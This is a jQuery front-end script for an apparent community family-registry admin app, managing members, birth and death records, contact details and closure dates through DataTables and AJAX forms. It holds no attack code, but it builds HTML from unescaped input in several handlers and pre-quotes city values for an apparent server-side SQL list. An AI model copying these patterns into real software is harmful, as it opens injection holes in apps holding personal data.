$('#txtDate').on("changeDate", function() {
  get_birth_death_data();
});

function get_birth_death_data()
{
  var ddlType = $('#ddlType').val();
  var txtDate = $('#txtDate').val();

  var buttons;
  var params =
          {
            'type': ddlType,
            'for_date': txtDate
          };

  table = $('#dt_bith_death_book').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_birth_death_book",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[9, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "first_name"},
              {"data": "middle_name"},
              {"data": "family_surname"},
              {"data": "birthdate"},
              {"data": "age"},
              {"data": "vatani"},
              {"data": "city"},
              {"data": "mobile_no",
                render: function (data, type, row) {
                  if (row.mobile_no != '')
                  {
                    var whatsapp = '';
                    if (row.whatsapp == 1) 
                      whatsapp = ' (W)'; 

                    var mobile_type = '';
                    if (row.mobile_type == 1) 
                      mobile_type = ' (H)'; 

                    return '<a href="tel:' + row.mobile_no + '">' + row.mobile_no + '</a>' + whatsapp + mobile_type;
                  }

                  return '<a href="tel:' + row.mobile_no + '">' + row.mobile_no + '</a>';
                }
              },
              {"data": "pfc_no"},
              {"data": "death_date"},
              {"data": "active", visible: false,
                render: function (data, type, row) {
                  return row.active_pfc + ' - ' + row.active_member;
                }
              },
            ]
          });
}

function get_darshika_close_date()
{
  var buttons;
  var params =
          {
          };

  table = $('#dt_darshika_close_dates').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_darshika_close_date",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "close_date"},
              {"data": "remarks"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-red" id="delete_close_date" data-id="' + row.id + '" ><i class="fa fa-trash i_link" title="Delete">Delete</i></a>';
                  return buttons;
                }
              },
            ]
          });
}

$('#frm_close_date').on('submit', function (event)
{
  event.preventDefault();

  if ($('#txtCloseDate').val() == '' || $('#txtRemarks').val() == '')
    return;

  var txtCloseDate = $('#txtCloseDate').val();
  var txtRemarks = $('#txtRemarks').val();

  $("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  var params =
          {
            'close_date': txtCloseDate,
            'remarks': txtRemarks
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/add_darshika_close_date",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");

                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "unity_family/darshika_close_date"; 
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$(document).on("click", "#delete_close_date", function ()
{
  var id = $(this).attr("data-id");

  if (confirm('Are you sure you want to delete close date?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_darshika_close_date",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function get_country_cities()
{
  var ddlCountry = $('#ddlCountry').val();
  var params =
          {
            'country': ddlCountry
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/get_cities",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {                    
                    $('#ddlCity').empty();

                    var data = response.data;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCity').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function get_family_details()
{
  var ddlVatani = $('#ddlVatani').val();
  var ddlSampraday = $('#ddlSampraday').val();
  var ddlGachchh = $('#ddlGachchh').val();
  var ddlCountry = $('#ddlCountry').val();
  var ddlCity = $('#ddlCity').val();

  if (ddlCity == null)
    ddlCity = "";

  if (ddlCity != "")
  {
    var arr_cities = ddlCity.toString().split(",");
    for (var i = 0; i < arr_cities.length; i++) 
    {
      arr_cities[i] = "'" + arr_cities[i] + "'";  
    }

    ddlCity = arr_cities.toString();
  }

  var params =
        {
          'vatani': ddlVatani,
          'sampraday': ddlSampraday,
          'gachchh': ddlGachchh,
          'country': ddlCountry,
          'cities': ddlCity
        };

  table = $('#dt_unity_family_details').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_family",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No family Details available currently!"
            },
            order: [[1, "asc"]],
            dom: 'Bfrtip',
            buttons: 
            [
              {
                extend: 'pdf',
                footer: false,
                exportOptions: 
                {
                  columns: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]
                }
              },
              {
                extend: 'excel',
                footer: false,
                exportOptions: 
                {
                  columns: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]
                }
              }         
            ],
            columns: [

              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "first_name"},
              {"data": "middle_name"},
              {"data": "family_surname"},
              {"data": "postal_surname"},
              {"data": "vatani"},
              {"data": "sampraday"},
              {"data": "gachchh"},
              {"data": "city"},
              {"data": "country"},
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_family/view_family/" + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details"></i> View</a>' + '<br/>' + 
                  '<a class = "btn default btn-xs bg-purple" id="edit_family" data-pfc="' + row.pfc_no + '"><i class="fa fa-edit i_link" title="Edit Family"></i> Edit</a>' + '<br/>' + 
                  '<a class = "btn default btn-xs bg-red" id="delete_family" data-pfc="' + row.pfc_no + '" ><i class="fa fa-trash i_link" title="Delete Family"></i> Delete</a>';
                  return buttons;
                }
              },
            ]
          });

  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/get_family_count",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {                    
                    $('#total_families').html(response.count);
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

$(document).on("click", "#edit_family", function ()
{
  var pfc_no = $(this).attr("data-pfc");

  var params =
          {
            'pfc_no': pfc_no
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/check_for_pfc",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    window.location = SITE_URL + "unity_family/edit_family/" + pfc_no; 
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$(document).on("click", "#delete_family", function ()
{
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to delete this family?'))
  {
    var params =
            {
              'pfc_no': pfc_no
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_family",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_family", function ()
{
  window.location = SITE_URL + "unity_family/add_family";
});

$(document).on("click", "#add_member", function ()
{
  var pfc_no = $(this).attr("data-pfc");
  
  window.location = SITE_URL + "unity_family/add_member/" + pfc_no;
});

$(document).on("click", "#edit_member", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  var params =
        {
          'pfc_no': pfc_no,
          'member_id': id
        };
 $.ajax(
        {
          method: 'POST',
          url: SITE_URL + "unity_family/check_member_request",
          data: params,
          cache: false,
          dataType: 'json'
        })
        .done(function (response)
        {
          try
          {
            var status = response.status;
            var message = response.message;
            if (status == true)
            {
              window.location = SITE_URL + "unity_family/edit_member/" + pfc_no + "/" + id;
            } 
            else 
            {
              notify_user("error", "Error", message);
            }
          } catch (e)
          {
            var message = "Exception while request. Please try again." + e;
            notify_user("error", "Error", message);
          }
        });
});

$(document).on("click", "#deathdate", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");
  var relation = $('#ddlRelationWithHead').val();
  var total_members = $('#total_members').val();

  $('#txt_id').val(id);
  $('#txt_pfc').val(pfc_no);
  $('#txt_relation').val(relation);
  $('#total_members').val(total_members);
  
  $('#add_deathdate').modal({backdrop: 'static', keyboard: false});
});

$('#frm_deathdate').on('submit', function (event)
{
  event.preventDefault();

  if ($('#txtDeathDate').val() == '')
    return;

  var txt_id = $('#txt_id').val();
  var txt_pfc = $('#txt_pfc').val();
  var relation = $('#txt_relation').val();
  var txtDeathDate = $('#txtDeathDate').val();
  var total_members = $('#total_members').val();

  if (relation.toLowerCase() == 'self')
  {
    if (total_members == 1)
    {
      if (confirm('This PFC has only one family member. This PFC will be closed.\r\nAre you sure you want to do request for adding death date?'))
      {
        $("#page_loader").addClass("show");
        $("#page_loader").removeClass("hide");

        var params =
                {
                  'id': txt_id,
                  'pfc_no': txt_pfc,
                  'txtDeathDate': txtDeathDate
                };
        $.ajax(
                {
                  type: "POST",
                  url: SITE_URL + "unity_family/add_deathdate",
                  data: params,
                  cache: false,
                  dataType: 'json',
                  success: function (response)
                  {
                    try
                    {
                        $("#page_loader").addClass("hide");
                        $("#page_loader").removeClass("show");

                        var status = response.status;
                        var message = response.message;

                        if (status == true)
                        {
                          call_final_submit();
                        } 
                        else 
                        {
                          notify_user("error", "Error", response.message);
                          window.location = SITE_URL + "unity_family/families";
                        }
                    } catch (e)
                    {
                      var message = "Exception while request. Please try again." + e;
                      notify_user("error", "Error", message);
                    }
                  }
                });
      }
    }
    else
    {
      txtDeathDate = txtDeathDate.replaceAll("/", "-");
      window.location = SITE_URL + "unity_family/add_new_head/" + txt_pfc + "/" + txt_id + "/" + txtDeathDate;
    }
  }
  else
  {
    if (confirm('Are you sure you want to do request for adding death date?'))
    {    
      $("#page_loader").addClass("show");
      $("#page_loader").removeClass("hide");

      var formData = new FormData(this);

      formData.append("id", txt_id);
      formData.append("pfc_no", txt_pfc);
      formData.append("txtDeathDate", txtDeathDate);

      $.ajax(
              {
                method: 'POST',
                url: SITE_URL + "unity_family/add_deathdate",
                data: formData,
                processData: false,
                contentType: false,
                cache: false,
                dataType: 'json'
              })
              .done(function (response)
              {
                try
                {
                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");

                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", message);
                    if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                    {
                      call_final_submit();
                    }
                    else
                    {
                      window.location = SITE_URL + "unity_family/edit_family/" + txt_pfc;
                    }
                  } 
                  else 
                  {
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              });
    }
  }
});

function get_member_details()
{
  var ddlFirstName = $('#ddlFirstName').val();
  var middle_name = $('#ddlMiddleName option[value=' + ddlFirstName + ']').text();
  var family_surname = $('#ddlFamilySurname option[value=' + ddlFirstName + ']').text();

  $('#txtMiddleName').val(middle_name);
  $('#txtFamilySurname').val(family_surname);
  $('#ddlRelationWithHead' + ddlFirstName).val('Self');
}

$('#frm_add_new_head').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for adding deathdate and changing new head?'))
  {    
    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push(this.value);
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).text());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("pfc_no", $('#pfc_no').val());
    formData.append("member_id", $('#member_id').val());
    formData.append("deathdate", $('#deathdate').val());
    formData.append("txtFirstName", $('#ddlFirstName option:selected').text());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtGrandFatherName", $('#txtGrandFatherName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("txtPostalSurname", $('#txtPostalSurname').val());
    formData.append("ddlVatani", $('#ddlVatani').val());
    formData.append("ddlSampraday", $('#ddlSampraday').val());
    formData.append("ddlGachchh", $('#ddlGachchh').val());
    formData.append("txtAddress1", $('#txtAddress1').val());
    formData.append("txtAddress2", $('#txtAddress2').val());
    formData.append("txtAddress3", $('#txtAddress3').val());
    formData.append("txtSubCity", $('#txtSubCity').val());
    formData.append("txtCity", $('#txtCity').val());
    formData.append("txtState", $('#txtState').val());
    formData.append("txtCountry", $('#txtCountry').val());
    formData.append("txtPincode", $('#txtPincode').val());

    formData.append("landline_data", read_table_data("dt_new_landline_nos", 0));
    formData.append("mobile_data", read_table_data("dt_new_mobile_nos", 0));
    formData.append("email_data", read_table_data("dt_new_emails", 0));

    formData.append("member_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var relation_name = "ddlRelationWithHead" + arr_ids[i];
      formData.append(relation_name, $('#' + relation_name).val());

      var order_name = "ddlOrder" + arr_ids[i];
      formData.append(order_name, $('#' + order_name).val());

      var status_name = "ddlMaritalStatus" + arr_ids[i];
      formData.append(status_name, $('#' + status_name).val());
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_new_head",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_family/families";
                } 
                else 
                {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$(document).on("click", "#del_landline", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Landline Details",
              'field_name': "landline_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_mobile", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Mobile Details",
              'field_name': "mobile_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_email", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Email Details",
              'field_name': "email_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_new_landline", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var rowCount = $('#dt_new_landline_nos > tbody > tr').length;

  $('#dt_new_landline_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + landline_name + '</td>' + 
      '<td>' + landline_no + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete Landline"> Delete</i></a></td>' +
      '</tr>');  

  $('#txtLandlineName').val("");
  $('#txtLandlineNo').val("");
});

$(document).on("click", "#add_new_mobile", function ()
{
  var mobile_no = $('#txtMobileNo').val();
  if (mobile_no == '')
    return;

  var rowCount = $('#dt_new_mobile_nos > tbody > tr').length;

  $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td class="mname">' + $('#ddlMobileName option:selected').text() + '</td>' + 
      '<td>' + mobile_no + '</td>' +
      '<td>' + $('#ddlMobileSendSms option:selected').text() + '</td>' +
      '<td>' + $('#ddlMobileWhatsapp option:selected').text() + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete Mobile"> Delete</i></a></td>' +
      '</tr>');  

  $('#txtMobileNo').val("");
  $('#ddlMobileSendSms').val("0");
  $('#ddlMobileWhatsapp').val("0");
});

$(document).on("click", "#add_new_email", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();

  if (email_name == '' || email_address == '')
    return;

  var rowCount = $('#dt_new_emails > tbody > tr').length;

  $('#dt_new_emails > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + email_name + '</td>' + 
      '<td>' + email_address + '</td>' +
      '<td>' + $('#ddlSendEmail option:selected').text() + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete Email"> Delete</i></a></td>' +
      '</tr>');  

  $('#txtEmailName').val("");
  $('#txtEmailAddress').val("");
  $('#ddlSendEmail').val("0");
});

$(document).on("click", "#del_row", function ()
{
  if (confirm('Are you sure you want to delete?'))
  {
    $(this).closest("tr").remove();
  }
});

$(document).on("click", "#add_new_member", function ()
{
  var file_name = "";
  var file_obj = null;

  if ($('#uploadFile').val() != '')
  {
    file_name = $('#uploadFile')[0].files[0]['name'];
    file_obj = $('#uploadFile')[0].files[0];
  }

  var variable1 = $('#txtFirstNameMember').val();
  var variable2 = $('#txtMiddleNameMember').val();
  var variable3 = $('#txtFamilySurnameMember').val();
  var variable4 = $('#ddlRelationWithHead').val();
  var variable5 = $('#ddlMaritalStatus').val();
  var variable6 = $('#ddlBloodGroup').val();
  var variable7 = $('#ddlDegree').val();
  var variable8 = $('#txtStudyDetail').val();
  var variable9 = $('#txtBirthDate').val();
  var variable10 = $('#txtMobileNumber').val();
  var variable11 = $('#ddlMobileSendSmsMember').val();
  var variable12 = $('#ddlMobileWhatsappMember').val();
  var variable13 = $('#ddlGender').val();
  var variable14 = $('#txtPresentActivity').val();
  var variable15 = $('#txtFILName').val();
  var variable16 = $('#txtFILVatani').val();
  var variable17 = $('#ddlActive').val();

  if (variable1 == '')
  {
    alert('First Name is required.');
    return;
  }
  else if (variable2 == '')
  {
    alert('Middle Name is required.');
    return;
  }
  else if (variable3 == '')
  {
    alert('Family Surname is required.');
    return;
  }
  else if (variable4 == '')
  {
    alert('Relation with Head is required.');
    return;
  }
  else if (variable5 == '')
  {
    alert('Marital Status is required.');
    return;
  }
  else if (variable6 == '')
  {
    alert('Blood Group is required.');
    return;
  }
  else if (variable7 == '')
  {
    alert('Degree is required.');
    return;
  }
  else if (variable9 == '')
  {
    alert('Date of Birth is required.');
    return;
  }
  else if (variable13 == '')
  {
    alert('Gender is required.');
    return;
  }
  else if ($('#uploadFile').val() == '')
  {
    alert('Photo is required.');
    return;
  }

  var isChecked = $('#cbNoMobile').is(':checked');
  if (!isChecked)
  {
    if (variable10.trim() == '')
    {
      alert('Mobile Number is required.');
      return;
    }
  }

  var rowCount = $('#dt_new_members > tbody > tr').length;

  $('#dt_new_members > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + '<div id="file' + rowCount + '" >' + file_name + '</div></td>' + 
      '<td>' + variable1 + '</td>' + 
      '<td>' + variable2 + '</td>' +
      '<td>' + variable3 + '</td>' +
      '<td class="relation">' + variable4 + '</td>' +
      '<td>' + variable5 + '</td>' +
      '<td>' + variable6 + '</td>' +
      '<td>' + variable7 + '</td>' +
      '<td>' + variable8 + '</td>' +
      '<td>' + variable9 + '</td>' +
      '<td>' + variable10 + '</td>' +
      '<td>' + variable11 + '</td>' +
      '<td>' + variable12 + '</td>' +
      '<td>' + variable13 + '</td>' +
      '<td>' + variable14 + '</td>' +
      '<td>' + variable15 + '</td>' +
      '<td>' + variable16 + '</td>' +
      '<td class="is_active">' + variable17 + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete Member"> Delete</i></a></td>' +
      '</tr>');

  $("#file" + rowCount).data("file",file_obj);

  $('#uploadFile').val("");
  $('#txtFirstNameMember').val("");
  $('#txtMiddleNameMember').val("");
  $('#txtFamilySurnameMember').val("");
  $('#ddlRelationWithHead').val("");
  $('#ddlMaritalStatus').val("");
  $('#ddlBloodGroup').val("");
  $('#ddlDegree').val("");
  $('#txtStudyDetail').val("");
  $('#txtBirthDate').val("");
  $('#txtMobileNumber').val("");
  $('#ddlMobileSendSmsMember').val("0");
  $('#ddlMobileWhatsappMember').val("0");
  $('#ddlGender').val("");
  $('#txtPresentActivity').val("");
  $('#txtFILName').val("");
  $('#txtFILVatani').val("");
  $('#ddlActive').val("0");
});

$(document).on("click", "#add_member_new", function ()
{
  var pfc_id = $(this).attr("data-pfc-id");
  var pfc_no = $(this).attr("data-pfc");
  
  window.location = SITE_URL + "unity_tasks/add_member/" + pfc_id + "/" + pfc_no;
});

$('#frm_add_member_new').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to add member?'))
  {    
    var pfc_id = $('#pfc_id').val();
    var pfc_no = $('#pfc_no').val();

    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("pfc_id", pfc_id);
    formData.append("pfc_no", pfc_no);
    formData.append("txtFirstName", $('#txtFirstName').val());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("ddlRelationWithHead", $('#ddlRelationWithHead').val());
    formData.append("ddlMaritalStatus", $('#ddlMaritalStatus').val());
    formData.append("ddlBloodGroup", $('#ddlBloodGroup').val());
    formData.append("ddlDegree", $('#ddlDegree').val());
    formData.append("txtStudyDetail", $('#txtStudyDetail').val());
    formData.append("txtBirthDate", $('#txtBirthDate').val());
    formData.append("txtMobileNumber", $('#txtMobileNumber').val());
    formData.append("ddlMobileSendSms", $('#ddlMobileSendSms').val());
    formData.append("ddlMobileWhatsapp", $('#ddlMobileWhatsapp').val());
    formData.append("ddlGender", $('#ddlGender').val());
    formData.append("txtPresentActivity", $('#txtPresentActivity').val());
    formData.append("txtFILName", $('#txtFILName').val());
    formData.append("txtFILVatani", $('#txtFILVatani').val());
    formData.append("ddlActive", $('#ddlActive').val());
    formData.append("ddlOrder", $('#ddlOrder').val());
    formData.append("uploadFile", $('#uploadFile')[0].files[0]);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_tasks/save_new_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_tasks/edit_new_family/" + pfc_id; 
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$(document).on("click", "#edit_member_new", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");
  
  window.location = SITE_URL + "unity_tasks/edit_member/" + pfc_no + "/" + id;
});

$('#frm_edit_member_new').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to update member details?'))
  {    
    var pfc_id = $('#pfc_id').val();

    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_tasks/save_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  // window.location = SITE_URL + "unity_tasks/edit_new_family/" + pfc_id; 
                  history.go(-1);
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_edit_family_new').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to update family details?'))
  {
    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).val());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push($(this).text());
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_tasks/save_new_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_tasks/new_family";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

